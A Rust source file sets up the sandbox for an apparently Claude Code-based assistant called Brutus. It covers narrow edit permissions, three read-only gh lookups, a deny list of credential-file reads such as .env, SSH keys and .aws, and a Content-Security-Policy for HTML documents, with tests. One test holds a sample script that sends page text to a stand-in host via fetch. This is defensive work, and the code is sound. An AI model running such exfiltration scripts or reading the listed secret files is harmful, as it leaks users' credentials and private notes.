//! Brutus's folder and what the app writes into it before every run.

use serde_json::{json, Value};
use std::fs;
use std::path::{Path, PathBuf};

pub(crate) fn dir() -> PathBuf {
    crate::config::config_dir().join("brutus")
}

const MEMORY_SEED: &str = "# Memory\n\nWhat Brutus keeps about you. You can edit or empty this file.\n";

/// Create the folder and `memory.md`, and return the folder's RESOLVED path: a permission
/// rule must name the real path (`/tmp` is `/private/tmp` on macOS) or it matches nothing.
pub(crate) fn ensure() -> Result<PathBuf, String> {
    let d = dir();
    fs::create_dir_all(&d).map_err(|e| e.to_string())?;
    let mem = d.join("memory.md");
    if !mem.exists() {
        fs::write(&mem, MEMORY_SEED).map_err(|e| e.to_string())?;
    }
    fs::create_dir_all(d.join("docs")).map_err(|e| e.to_string())?;
    remove_obsolete(&d);
    fs::canonicalize(&d).map_err(|e| e.to_string())
}

/// Files an earlier version kept in his folder for its reminders. He can read his folder,
/// and these hold old session names, so they go.
const OBSOLETE: [&str; 2] = ["nudges.json", "triage.json"];
fn remove_obsolete(d: &Path) {
    for f in OBSOLETE {
        match fs::remove_file(d.join(f)) {
            Err(e) if e.kind() != std::io::ErrorKind::NotFound => log::warn!("brutus: could not remove {f}: {e}"),
            _ => {}
        }
    }
}

/// The writes he is allowed: his memory, the documents he writes when asked for one, and
/// the `notes.md` of the sessions in each category folder in `notes_dirs` (the folders
/// from `category_dirs`). A session is `<category>/<slug>/notes.md`, so the rule matches
/// that depth only: a notes.md deeper down, in a repo cloned under a category, stays
/// read-only, as does everything else there. A folder whose path holds a glob character
/// gets no rule: the pattern would match other folders than the one named.
/// `Edit(…)` covers every file-editing tool — Claude Code ignores `Write(…)` rules — and
/// `//` makes the path absolute; one `/` would be relative to this settings file and
/// silently deny everything.
pub(crate) fn settings_json(resolved_dir: &Path, notes_dirs: &[String]) -> Value {
    let mem = resolved_dir.join("memory.md");
    let archive = resolved_dir.join("memory-archive.md");
    let docs = resolved_dir.join("docs");
    // The archive is his too: a fact the user retracts has to come out of both files.
    let mut allow = vec![
        format!("Edit(/{})", mem.to_string_lossy()),
        format!("Edit(/{})", archive.to_string_lossy()),
        format!("Edit(/{}/**)", docs.to_string_lossy()),
    ];
    for d in notes_dirs {
        if has_glob_char(d) {
            log::warn!("brutus: {d} holds a glob character, so he cannot edit the notes in it");
            continue;
        }
        allow.push(format!("Edit(/{d}/*/notes.md)"));
    }
    allow.extend(LOOKUPS.iter().map(|s| s.to_string()));
    json!({ "permissions": {
        "allow": allow,
        "deny": SECRET_READS,
    } })
}

/// What he may look up himself, and nothing more: pull requests through three read-only `gh`
/// commands. Under `dontAsk` every other command is refused, a chained `; cmd`, a pipe, a
/// redirection or a `$(cmd)` included.
pub(crate) const LOOKUPS: [&str; 3] = ["Bash(gh search prs:*)", "Bash(gh pr view:*)", "Bash(gh pr checks:*)"];

/// A character a permission pattern reads as a glob rather than as itself.
pub(crate) fn has_glob_char(path: &str) -> bool {
    path.chars().any(|c| matches!(c, '*' | '?' | '[' | ']' | '{' | '}' | '(' | ')'))
}

/// A document he may name: one plain `.md` or `.html` file directly in his docs folder.
pub(crate) fn valid_doc_name(name: &str) -> bool {
    let ext_ok = name.ends_with(".md") || name.ends_with(".html");
    ext_ok
        && !name.starts_with('.')
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
}

/// The policy an HTML doc is opened under: no script, no request of any kind, inline style
/// and embedded images only. Browsers enforce every policy a page carries, so one placed
/// first holds whatever the document declares after it.
const DOC_CSP: &str = "default-src 'none'; style-src 'unsafe-inline'; img-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'";

/// The HTML he wrote, preceded by that policy.
pub(crate) fn sealed_html(html: &str) -> String {
    format!("<meta http-equiv=\"Content-Security-Policy\" content=\"{DOC_CSP}\">\n{html}")
}

/// Files he must not read even inside a folder he may: a category folder can hold whole
/// repos, `.env` files included. Absolute (`//`) on purpose — measured: `Read(**/.env)` is
/// relative to this settings file and blocked nothing, `Read(//**/.env)` blocked the read.
/// Read rules cover Grep and Glob too.
const SECRET_READS: [&str; 19] = [
    "Read(//**/.env)",
    "Read(//**/.env.*)",
    "Read(//**/.ssh/**)",
    "Read(//**/*.pem)",
    "Read(//**/*.key)",
    "Read(//**/id_rsa*)",
    "Read(//**/id_ed25519*)",
    "Read(//**/*secret*.json)",
    "Read(//**/.netrc)",
    "Read(//**/.npmrc)",
    "Read(//**/.envrc)",
    "Read(//**/.git-credentials)",
    "Read(//**/credentials*.json)",
    "Read(//**/.aws/**)",
    "Read(//**/*.p12)",
    "Read(//**/*.jks)",
    "Read(//**/*.keystore)",
    "Read(//**/*.tfvars)",
    "Read(//**/.pypirc)",
];

/// Existing folders only, canonicalized, deduped, and never `home` or one of its
/// ancestors: under `--restricted` these folders ARE the read boundary, and the category
/// ones also bound where he may edit a notes.md.
fn push_dir(out: &mut Vec<String>, home: &Path, p: &str, kind: &str) {
    if p.trim().is_empty() {
        return;
    }
    let c = match fs::canonicalize(p) {
        Ok(c) => c,
        Err(e) => {
            log::warn!("brutus: the {kind} folder {p} cannot be resolved ({e}); he cannot read it");
            return;
        }
    };
    if !c.is_dir() || home.starts_with(&c) {
        return;
    }
    let s = c.to_string_lossy().into_owned();
    if !out.contains(&s) {
        out.push(s);
    }
}

fn canonical_home(home: &Path) -> PathBuf {
    fs::canonicalize(home).unwrap_or_else(|_| home.to_path_buf())
}

/// The category folders, where the sessions' notes.md live — never a space root, which
/// can be a whole repo tree or `~` itself.
pub(crate) fn category_dirs(cfg: &Value, home: &Path) -> Vec<String> {
    let home = canonical_home(home);
    let mut out: Vec<String> = Vec::new();
    for sd in cfg.get("scanDirs").and_then(Value::as_array).into_iter().flatten() {
        if let Some(b) = sd.get("base").and_then(Value::as_str) {
            push_dir(&mut out, &home, b, "category");
        }
    }
    out
}

/// What he may read: the category folders and the knowledge folders.
pub(crate) fn read_dirs(cfg: &Value, home: &Path) -> Vec<String> {
    let mut out = category_dirs(cfg, home);
    let home = canonical_home(home);
    for r in cfg.get("roots").and_then(Value::as_array).into_iter().flatten() {
        if let Some(v) = r.get("vaultPath").and_then(Value::as_str) {
            push_dir(&mut out, &home, v, "knowledge");
        }
    }
    out
}

fn cell(v: &str) -> String {
    v.replace('|', "/").replace('\n', " ").trim().to_string()
}

fn strs(v: &Value, key: &str) -> Vec<String> {
    v.get(key)
        .and_then(Value::as_array)
        .map(|a| a.iter().filter_map(Value::as_str).map(str::to_string).collect())
        .unwrap_or_default()
}

fn tickets_cell(s: &Value) -> String {
    let mut tickets = strs(s, "tickets");
    if tickets.is_empty() {
        if let Some(t) = s.get("ticket").and_then(Value::as_str).filter(|t| !t.is_empty()) {
            tickets.push(t.to_string());
        }
    }
    let states = strs(s, "ticketStates");
    tickets
        .iter()
        .map(|t| {
            let st = states.iter().find_map(|l| l.strip_prefix(&format!("{t}: ")));
            match st {
                Some(w) => format!("{t} ({w})"),
                None => t.clone(),
            }
        })
        .collect::<Vec<_>>()
        .join(", ")
}

fn prs_cell(s: &Value, prs: &Value) -> String {
    let mut links = strs(s, "prLinks");
    if links.is_empty() {
        if let Some(l) = s.get("prLink").and_then(Value::as_str).filter(|l| !l.is_empty()) {
            links.push(l.to_string());
        }
    }
    links
        .iter()
        .map(|u| {
            let n = u.rsplit('/').next().unwrap_or(u);
            match prs.get(u).and_then(|p| p.get("state")).and_then(Value::as_str) {
                Some(st) => format!("#{n} ({st})"),
                None => format!("#{n}"),
            }
        })
        .collect::<Vec<_>>()
        .join(", ")
}

fn row(s: &Value, status: &str, prs: &Value) -> String {
    let f = |k: &str| s.get(k).and_then(Value::as_str).unwrap_or("");
    let last = [f("lastActivity"), f("lastActivityAt"), f("updatedAt")]
        .into_iter()
        .find(|v| !v.is_empty())
        .unwrap_or("");
    format!(
        "| {} | {} | {} | {} | {} | {} | {} | {} |",
        cell(f("name")), cell(f("root")), cell(f("category")), cell(status),
        cell(&tickets_cell(s)), cell(&prs_cell(s, prs)), cell(last), cell(f("notesPath")),
    )
}

/// The dashboard as the app sees it. Live sessions carry their process status; stale ones
/// are listed as such; closed ones only from `cutoff` (YYYY-MM-DD) on; archived never.
pub(crate) fn dashboard_md(
    live: &[Value], hist: &Value, prs: &Value, knowledge: &[String], cutoff: &str, stamp: &str,
) -> String {
    let mut md = format!(
        "# Dashboard\n\nGenerated {stamp}. Knowledge folders: {}\n\n\
         | Session | Space | Category | Status | Tickets | PRs | Last activity | Notes |\n\
         |---|---|---|---|---|---|---|---|\n",
        if knowledge.is_empty() { "none".to_string() } else { knowledge.join(", ") }
    );
    for s in live {
        let st = s.get("status").and_then(Value::as_str).unwrap_or("idle");
        md.push_str(&row(s, st, prs));
        md.push('\n');
    }
    for s in hist.get("stale").and_then(Value::as_array).into_iter().flatten() {
        md.push_str(&row(s, "stale", prs));
        md.push('\n');
    }
    for s in hist.get("closed").and_then(Value::as_array).into_iter().flatten() {
        let date = s.get("historyDate").and_then(Value::as_str).unwrap_or("");
        if date >= cutoff {
            md.push_str(&row(s, &format!("closed {date}"), prs));
            md.push('\n');
        }
    }
    md
}

pub(crate) fn memory_count(text: &str) -> usize {
    text.lines().filter(|l| l.trim_start().starts_with("- ")).count()
}

fn bullet_body(line: &str) -> &str {
    line.trim_start().trim_start_matches("- ").trim_start()
}

fn is_bullet(line: &str) -> bool {
    line.trim_start().starts_with("- ")
}

/// A bullet is pinned only when `pin:` is the first token of the fact, optionally after
/// the `YYYY-MM-DD` date: `- 2026-09-23 pin: …`. A word that merely starts with "pin"
/// (`ping`, `pinch`) is not a pin, and neither is `pin` buried mid-sentence.
fn is_pinned(line: &str) -> bool {
    let b = bullet_body(line);
    let rest = match bullet_date(line) {
        Some(d) => b.get(d.len()..).unwrap_or("").trim_start(),
        None => b,
    };
    rest.len() >= 4 && rest.as_bytes()[..4].eq_ignore_ascii_case(b"pin:")
}

fn bullet_date(line: &str) -> Option<&str> {
    let d = bullet_body(line).get(..10)?;
    let bytes = d.as_bytes();
    (bytes.len() == 10
        && bytes[4] == b'-'
        && bytes[7] == b'-'
        && bytes.iter().enumerate().all(|(i, c)| i == 4 || i == 7 || c.is_ascii_digit()))
    .then_some(d)
}

/// Drop the oldest unpinned bullets until `text` fits in `max_bytes`. The kept file and
/// the removed bullets (oldest first) are returned. A `pin:` fact and every non-bullet
/// line stay. Dated bullets go before undated ones, so a hand-written note with no date
/// outlives a year-old dated fact. Under the cap, `text` is returned as-is. If the pins
/// and the prose alone are already over the cap, nothing is archived: dropping every
/// unpinned bullet would not fit, and the next turn would archive the same facts again.
pub(crate) fn prune_memory(text: &str, max_bytes: usize) -> (String, Vec<String>) {
    if text.len() <= max_bytes {
        return (text.to_string(), Vec::new());
    }
    let newline = text.ends_with('\n');
    let lines: Vec<&str> = text.lines().collect();
    let mut dated: Vec<(String, usize)> = lines
        .iter()
        .enumerate()
        .filter(|(_, l)| is_bullet(l) && !is_pinned(l))
        .filter_map(|(i, l)| bullet_date(l).map(|d| (d.to_string(), i)))
        .collect();
    dated.sort_by(|a, b| a.0.cmp(&b.0).then(a.1.cmp(&b.1)));
    let mut order: Vec<usize> = dated.into_iter().map(|(_, i)| i).collect();
    order.extend(
        lines
            .iter()
            .enumerate()
            .filter(|(_, l)| is_bullet(l) && !is_pinned(l) && bullet_date(l).is_none())
            .map(|(i, _)| i),
    );
    let render = |dropped: &std::collections::BTreeSet<usize>| {
        let mut s = lines
            .iter()
            .enumerate()
            .filter(|(i, _)| !dropped.contains(i))
            .map(|(_, l)| *l)
            .collect::<Vec<_>>()
            .join("\n");
        if newline && !s.is_empty() {
            s.push('\n');
        }
        s
    };
    let mut dropped = std::collections::BTreeSet::new();
    let mut archived = Vec::new();
    for i in order {
        dropped.insert(i);
        archived.push(lines[i].to_string());
        let kept = render(&dropped);
        if kept.len() <= max_bytes {
            return (kept, archived);
        }
    }
    let kept = render(&dropped);
    if kept.len() > max_bytes {
        return (text.to_string(), Vec::new());
    }
    (kept, archived)
}

/// True when `cwd` is Brutus's folder — his runs are Claude Code processes like any other,
/// and must not be listed as sessions.
pub(crate) fn is_brutus_cwd(cwd: &str) -> bool {
    if cwd.is_empty() {
        return false;
    }
    let mine = fs::canonicalize(dir()).unwrap_or_else(|_| dir());
    let theirs = fs::canonicalize(cwd).unwrap_or_else(|_| PathBuf::from(cwd));
    theirs == mine
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn settings_allow_edits_on_his_memory_and_his_docs_and_the_lookups_only() {
        let s = settings_json(Path::new("/private/tmp/x/brutus"), &[]);
        let mut want = vec![
            "Edit(//private/tmp/x/brutus/memory.md)".to_string(),
            "Edit(//private/tmp/x/brutus/memory-archive.md)".to_string(),
            "Edit(//private/tmp/x/brutus/docs/**)".to_string(),
        ];
        want.extend(LOOKUPS.iter().map(|s| s.to_string()));
        assert_eq!(s["permissions"]["allow"], json!(want));
    }

    // He may edit a session's notes.md, under each category folder and nowhere else: no
    // rule names a whole folder, and none is relative.
    #[test]
    fn settings_allow_notes_md_under_each_category_folder_and_nothing_broader() {
        let cats = vec!["/w/space/BUG".to_string(), "/w/other/FEAT".to_string()];
        let s = settings_json(Path::new("/cfg/brutus"), &cats);
        let allow: Vec<String> = serde_json::from_value(s["permissions"]["allow"].clone()).unwrap();
        assert_eq!(allow[..5], [
            "Edit(//cfg/brutus/memory.md)",
            "Edit(//cfg/brutus/memory-archive.md)",
            "Edit(//cfg/brutus/docs/**)",
            "Edit(//w/space/BUG/*/notes.md)",
            "Edit(//w/other/FEAT/*/notes.md)",
        ]);
        assert_eq!(allow[5..], LOOKUPS);
        for rule in allow.iter().filter(|r| r.starts_with("Edit(")) {
            assert!(rule.starts_with("Edit(//"), "a rule without // matches nothing: {rule}");
            assert!(!rule.contains("//**"), "a rule open to the whole disk: {rule}");
        }
        for c in &cats {
            assert!(!allow.contains(&format!("Edit(/{c}/**)")), "the whole folder {c} is writable");
            assert!(allow.iter().filter(|r| r.contains(c.as_str())).all(|r| r.ends_with(&format!("{c}/*/notes.md)"))), "{c}: {allow:?}");
        }
        assert!(!allow.iter().any(|r| r.contains("/**/notes.md")), "a notes.md at any depth is writable: {allow:?}");
    }

    // A glob character in a folder's own name would widen the rule to other folders.
    #[test]
    fn a_category_folder_with_a_glob_character_gets_no_notes_rule() {
        let cats: Vec<String> = ["/w/a*b", "/w/q?", "/w/[x]", "/w/{y}", "/w/(z)", "/w/ok"].iter().map(|s| s.to_string()).collect();
        let allow = settings_json(Path::new("/cfg/brutus"), &cats)["permissions"]["allow"].clone();
        let allow: Vec<String> = serde_json::from_value(allow).unwrap();
        assert_eq!(allow.iter().filter(|r| r.ends_with("/notes.md)")).collect::<Vec<_>>(), vec!["Edit(//w/ok/*/notes.md)"]);
    }

    #[test]
    fn the_reminder_files_of_an_earlier_version_are_removed_and_nothing_else() {
        let t = std::env::temp_dir().join(format!("ao-brutus-obsolete-{}", std::process::id()));
        let _ = fs::remove_dir_all(&t);
        fs::create_dir_all(&t).unwrap();
        for f in ["nudges.json", "triage.json", "memory.md", "conversation.json"] {
            fs::write(t.join(f), "{}").unwrap();
        }
        remove_obsolete(&t);
        remove_obsolete(&t);   // already gone: not an error
        assert!(!t.join("nudges.json").exists() && !t.join("triage.json").exists());
        assert!(t.join("memory.md").exists() && t.join("conversation.json").exists());
        let _ = fs::remove_dir_all(&t);
    }

    // The folders whose notes.md he may edit are the category folders he reads, never a
    // knowledge folder, a space root or home.
    #[test]
    fn notes_are_editable_only_in_the_category_folders() {
        let t = std::env::temp_dir().join(format!("ao-brutus-cats-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&t);
        let home = t.join("home");
        for d in ["home/work/BUG", "home/vault"] {
            std::fs::create_dir_all(t.join(d)).unwrap();
        }
        let h = home.to_string_lossy();
        let cfg = json!({
            "scanDirs": [{ "base": format!("{h}/work/BUG") }, { "base": format!("{h}") }],
            "roots": [{ "path": format!("{h}/work"), "vaultPath": format!("{h}/vault") }],
        });
        let canon = |p: &str| std::fs::canonicalize(t.join(p)).unwrap().to_string_lossy().into_owned();
        assert_eq!(category_dirs(&cfg, &home), vec![canon("home/work/BUG")]);
        let _ = std::fs::remove_dir_all(&t);
    }

    #[test]
    fn a_doc_name_is_one_plain_file_in_his_docs_folder() {
        for ok in ["brief.md", "perf-dossier.html", "GOSDK-1_notes.v2.md"] {
            assert!(valid_doc_name(ok), "{ok}");
        }
        for bad in ["../memory.md", "a/b.md", ".hidden.md", "x.sh", "x.htm", "", "x.md\n", "x .md"] {
            assert!(!valid_doc_name(bad), "{bad:?}");
        }
    }

    // A doc is written from notes that other people and sessions wrote, so its HTML may
    // carry a script that sends them somewhere. The copy that is opened forbids every
    // script and every request, whatever the file itself declares.
    #[test]
    fn an_html_doc_opens_sealed_against_scripts_and_requests() {
        let sealed = sealed_html("<html><head><script>fetch('https://x.example/?'+document.body.innerText)</script></head><body>hi</body></html>");
        let csp = sealed.split('\n').next().unwrap();
        assert!(csp.starts_with("<meta http-equiv=\"Content-Security-Policy\""), "{csp}");
        assert!(csp.contains("default-src 'none'") && !csp.contains("script-src") && csp.contains("connect-src 'none'"));
        assert!(sealed.ends_with("</html>"), "the document itself is kept as written");
    }

    // A category folder can hold whole repos, .env files included — the review found
    // three on this machine. Measured: Read(**/.env) blocked nothing (relative to the
    // settings file), Read(//**/.env) blocked the read. Every deny rule is absolute.
    #[test]
    fn secrets_are_denied_by_absolute_patterns_even_inside_a_readable_folder() {
        let deny = settings_json(Path::new("/x"), &[])["permissions"]["deny"].clone();
        let deny: Vec<String> = serde_json::from_value(deny).unwrap();
        for must in ["Read(//**/.env)", "Read(//**/.env.*)", "Read(//**/.ssh/**)", "Read(//**/*.pem)", "Read(//**/*secret*.json)"] {
            assert!(deny.iter().any(|d| d == must), "missing {must}: {deny:?}");
        }
        assert!(deny.iter().all(|d| d.starts_with("Read(//")), "a pattern without // matches nothing: {deny:?}");
    }

    // The review found these still readable inside a category folder.
    #[test]
    fn credentials_beyond_env_and_keys_are_denied_too() {
        let deny = settings_json(Path::new("/x"), &[])["permissions"]["deny"].clone();
        let deny: Vec<String> = serde_json::from_value(deny).unwrap();
        for must in ["Read(//**/.envrc)", "Read(//**/.git-credentials)", "Read(//**/credentials*.json)",
                     "Read(//**/.aws/**)", "Read(//**/*.p12)", "Read(//**/*.jks)", "Read(//**/*.keystore)",
                     "Read(//**/*.tfvars)", "Read(//**/.pypirc)"] {
            assert!(deny.iter().any(|d| d == must), "missing {must}: {deny:?}");
        }
    }

    // The probe replays these rules against the real claude; it must replay all of them.
    #[test]
    fn the_sandbox_probe_uses_the_same_deny_rules() {
        let probe = include_str!("../../scripts/probe-brutus-sandbox.sh");
        for rule in SECRET_READS {
            assert!(probe.contains(&format!("\"{rule}\"")), "probe-brutus-sandbox.sh lacks {rule}");
        }
        assert!(probe.contains("/space/BUG/*/notes.md)"), "probe-brutus-sandbox.sh lacks the notes.md rule");
    }

    #[test]
    fn reads_are_the_category_and_knowledge_folders_never_a_root_or_home() {
        let t = std::env::temp_dir().join(format!("ao-brutus-dirs-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&t);
        let home = t.join("home");
        for d in ["home/work/BUG", "home/work/FEAT", "home/vault"] {
            std::fs::create_dir_all(t.join(d)).unwrap();
        }
        let h = home.to_string_lossy();
        let cfg = json!({
            "scanDirs": [
                { "base": format!("{h}/work/BUG") }, { "base": format!("{h}/work/FEAT") },
                { "base": format!("{h}/work/BUG") },          // duplicate
                { "base": format!("{h}/work/GONE") },         // does not exist
                { "base": format!("{h}") },                   // a category AT home: refused
            ],
            "roots": [
                { "path": format!("{h}/work"), "vaultPath": format!("{h}/vault") },
                { "path": format!("{h}") },                   // a root at home: never passed
            ],
        });
        let dirs = read_dirs(&cfg, &home);
        let canon = |p: &str| std::fs::canonicalize(t.join(p)).unwrap().to_string_lossy().into_owned();
        assert_eq!(dirs, vec![canon("home/work/BUG"), canon("home/work/FEAT"), canon("home/vault")]);
        let _ = std::fs::remove_dir_all(&t);
    }

    #[test]
    fn the_dashboard_lists_live_stale_and_recent_closed_but_not_old_or_archived() {
        let live = vec![json!({ "name": "checkout", "root": "Work", "category": "FEAT", "status": "waiting",
            "tickets": ["FEAT-1", "FEAT-2"], "ticketStates": ["FEAT-1: In Review"],
            "prLinks": ["https://github.com/o/r/pull/12"], "lastActivity": "2026-09-23 10:00",
            "notesPath": "/w/FEAT/checkout/notes.md" })];
        let hist = json!({
            "stale": [{ "name": "old-export", "category": "FEAT", "historyDate": "2026-09-10", "notesPath": "/w/FEAT/old/notes.md" }],
            "closed": [
                { "name": "recent", "category": "BUG", "historyDate": "2026-09-20", "notesPath": "/w/BUG/recent/notes.md" },
                { "name": "ancient", "category": "BUG", "historyDate": "2026-08-01", "notesPath": "/w/BUG/ancient/notes.md" },
            ],
            "archived": [{ "name": "gone", "category": "BUG", "historyDate": "2026-09-22", "notesPath": "/x" }],
        });
        let prs = json!({ "https://github.com/o/r/pull/12": { "state": "merged" } });
        let md = dashboard_md(&live, &hist, &prs, &["/v".to_string()], "2026-09-09", "2026-09-23 10:05");
        assert!(md.contains("| checkout | Work | FEAT | waiting | FEAT-1 (In Review), FEAT-2 | #12 (merged) | 2026-09-23 10:00 | /w/FEAT/checkout/notes.md |"), "{md}");
        assert!(md.contains("| old-export |") && md.contains("| stale |"));
        assert!(md.contains("| recent |") && md.contains("closed 2026-09-20"));
        assert!(!md.contains("ancient"), "closed before the cutoff is left out");
        assert!(!md.contains("gone"), "archived is left out");
        assert!(md.contains("Knowledge folders: /v"));
        assert!(md.contains("Generated 2026-09-23 10:05"));
    }

    #[test]
    fn a_pipe_in_a_name_cannot_break_the_table() {
        let live = vec![json!({ "name": "a|b", "category": "FEAT", "status": "idle", "notesPath": "/n" })];
        let md = dashboard_md(&live, &json!({}), &json!({}), &[], "2026-01-01", "x");
        assert!(md.contains("| a/b |"));
    }

    #[test]
    fn memory_counts_bullets_only() {
        assert_eq!(memory_count("# Memory\n\n- 2026-09-23 likes short answers\n- x\ntext\n"), 2);
        assert_eq!(memory_count(""), 0);
    }

    #[test]
    fn memory_under_the_cap_is_left_alone_including_its_bytes() {
        let text = "# Memory\n\n- 2026-09-23 likes short answers\n";
        let (kept, archived) = prune_memory(text, 4_096);
        assert_eq!(kept, text);
        assert!(archived.is_empty());
    }

    #[test]
    fn memory_prune_drops_dated_facts_before_an_undated_note() {
        let text = "\
# Memory

- 2026-01-01 old fact
- 2026-06-01 newer fact
- pin: keep me forever and this line is long
- undated leftover
";
        let (kept, archived) = prune_memory(text, 90);
        assert!(kept.starts_with("# Memory\n"), "{kept}");
        assert!(kept.contains("pin: keep me forever"), "{kept}");
        assert!(kept.contains("undated leftover"), "{kept}");
        assert!(!kept.contains("2026-01-01"), "{kept}");
        assert!(!kept.contains("2026-06-01"), "{kept}");
        assert!(kept.len() <= 90, "{} bytes:\n{kept}", kept.len());
        assert_eq!(
            archived,
            vec!["- 2026-01-01 old fact".to_string(), "- 2026-06-01 newer fact".to_string()]
        );
    }

    #[test]
    fn a_pin_is_the_pin_token_and_a_word_like_ping_is_not() {
        assert!(is_pinned("- pin: keep"));
        assert!(is_pinned("- 2026-09-23 pin: keep"));
        assert!(is_pinned("- Pin: keep"));
        assert!(!is_pinned("- 2026-01-02 PR reviews: ping me on Slack"));
        assert!(!is_pinned("- pinning this down later"));
        assert!(!is_pinned("- (pin) keep"));
    }

    #[test]
    fn pins_and_prose_over_the_cap_archive_nothing() {
        let pin = format!("- pin: {}\n", "x".repeat(80));
        let text = format!("# Memory\n\n{pin}- 2026-01-01 transient\n");
        let (kept, archived) = prune_memory(&text, 40);
        assert_eq!(kept, text);
        assert!(archived.is_empty(), "{archived:?}");
    }
}
